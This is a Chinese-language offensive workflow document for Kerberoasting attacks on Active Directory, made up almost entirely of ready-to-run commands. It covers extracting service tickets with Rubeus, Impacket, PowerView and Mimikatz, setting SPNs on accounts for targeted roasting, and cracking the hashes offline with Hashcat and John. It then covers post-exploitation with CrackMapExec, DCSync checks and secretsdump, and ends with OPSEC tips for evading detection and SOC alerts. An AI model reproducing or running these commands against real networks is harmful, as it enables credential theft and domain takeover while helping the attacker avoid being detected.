# Kerberoasting 攻击工作流程

## 工作流程 1：使用 Rubeus 进行 Kerberoasting（Windows）

### 步骤 1：枚举可 Kerberoast 的账户
```powershell
# 列出所有可 Kerberoast 的用户
.\Rubeus.exe kerberoast /stats

# 完整 Kerberoasting - 请求所有 SPN 票据
.\Rubeus.exe kerberoast /outfile:kerberoast_hashes.txt

# 针对特定用户
.\Rubeus.exe kerberoast /user:svc_sql /outfile:svc_sql_hash.txt

# 专门请求 RC4 加密票据
.\Rubeus.exe kerberoast /rc4opsec /outfile:rc4_hashes.txt

# 请求 AES 票据
.\Rubeus.exe kerberoast /aes /outfile:aes_hashes.txt

# 从不同域进行 Kerberoasting
.\Rubeus.exe kerberoast /domain:child.targetdomain.local /outfile:child_hashes.txt
```

### 步骤 2：定向 Kerberoasting（对具有 GenericWrite 权限的账户设置 SPN）
```powershell
# 如果对某账户具有 GenericWrite/GenericAll 权限，则设置 SPN
Set-DomainObject -Identity targetuser -Set @{serviceprincipalname='nonexistent/SERVICE'}

# 为新设置的 SPN 请求 TGS 票据
.\Rubeus.exe kerberoast /user:targetuser /outfile:targeted_hash.txt

# 清理 - 移除 SPN
Set-DomainObject -Identity targetuser -Clear serviceprincipalname
```

## 工作流程 2：使用 Impacket 进行 Kerberoasting（Linux）

### 步骤 1：远程 Kerberoasting
```bash
# 使用密码进行基本 Kerberoasting
impacket-GetUserSPNs targetdomain.local/user:Password123 -dc-ip 10.0.0.1 -request -outputfile kerberoast.txt

# 使用 NTLM 哈希（哈希传递，Pass-the-Hash）
impacket-GetUserSPNs targetdomain.local/user -hashes :aad3b435b51404eeaad3b435b51404ee:NTHASH -dc-ip 10.0.0.1 -request

# 针对特定用户
impacket-GetUserSPNs targetdomain.local/user:Password123 -dc-ip 10.0.0.1 -request -outputfile kerberoast.txt -target-domain targetdomain.local

# 仅枚举，不请求票据
impacket-GetUserSPNs targetdomain.local/user:Password123 -dc-ip 10.0.0.1
```

## 工作流程 3：使用 PowerView 进行 Kerberoasting（PowerShell）

```powershell
# 导入 PowerView
Import-Module .\PowerView.ps1

# 查找所有带 SPN 的用户
Get-DomainUser -SPN | Select-Object samaccountname, serviceprincipalname, admincount

# 获取详细 SPN 信息
Get-DomainUser -SPN -Properties samaccountname,serviceprincipalname,pwdlastset,lastlogon,admincount

# 使用内置 cmdlet 请求 TGS 票据
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/sqlserver.targetdomain.local:1433"

# 使用 Mimikatz 从内存导出票据
Invoke-Mimikatz -Command '"kerberos::list /export"'
```

## 工作流程 4：离线密码破解

### Hashcat
```bash
# RC4 加密票据（etype 23）- Hashcat 模式 13100
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt --rules-file /usr/share/hashcat/rules/best64.rule

# AES-128 票据（etype 17）- Hashcat 模式 19700
hashcat -m 19700 aes_hashes.txt /usr/share/wordlists/rockyou.txt

# AES-256 票据（etype 18）- Hashcat 模式 19800
hashcat -m 19800 aes_hashes.txt /usr/share/wordlists/rockyou.txt

# 使用企业密码自定义规则
hashcat -m 13100 kerberoast.txt wordlist.txt -r corporate.rule

# 掩码暴力破解（例如 Summer2024!）
hashcat -m 13100 kerberoast.txt -a 3 '?u?l?l?l?l?l?d?d?d?d?s'

# 字典 + 规则组合
hashcat -m 13100 kerberoast.txt wordlist.txt -r /usr/share/hashcat/rules/d3ad0ne.rule -r /usr/share/hashcat/rules/toggles1.rule
```

### John the Ripper
```bash
# 破解 Kerberoast 哈希
john --format=krb5tgs kerberoast.txt --wordlist=/usr/share/wordlists/rockyou.txt

# 使用规则
john --format=krb5tgs kerberoast.txt --wordlist=wordlist.txt --rules=KoreLogicRulesAppend4Num
```

## 工作流程 5：后渗透利用

### 凭据验证
```bash
# 使用 CrackMapExec 验证破解出的凭据
crackmapexec smb 10.0.0.0/24 -u svc_sql -p 'CrackedPassword123!'

# 检查账户在哪些地方有管理员权限
crackmapexec smb 10.0.0.0/24 -u svc_sql -p 'CrackedPassword123!' --shares

# 检查 DCSync 权限
crackmapexec smb 10.0.0.1 -u svc_sql -p 'CrackedPassword123!' -M dcsync

# 使用凭据进行进一步枚举
impacket-secretsdump targetdomain.local/svc_sql:'CrackedPassword123!'@10.0.0.1
```

## 操作安全（OPSEC）注意事项

1. 每次只请求少量账户的票据，避免触发检测
2. 优先使用 AES 票据而非 RC4 - RC4 请求可能触发告警
3. 在 Rubeus 中使用 /rc4opsec 标志，避免对支持 AES 的账户请求 RC4
4. 将请求分散到不同时间段，而非一次性批量请求
5. 优先针对密码修改日期较早的账户（更可能使用弱密码）
6. 注意蜜罐 SPN，可能向 SOC 发出告警
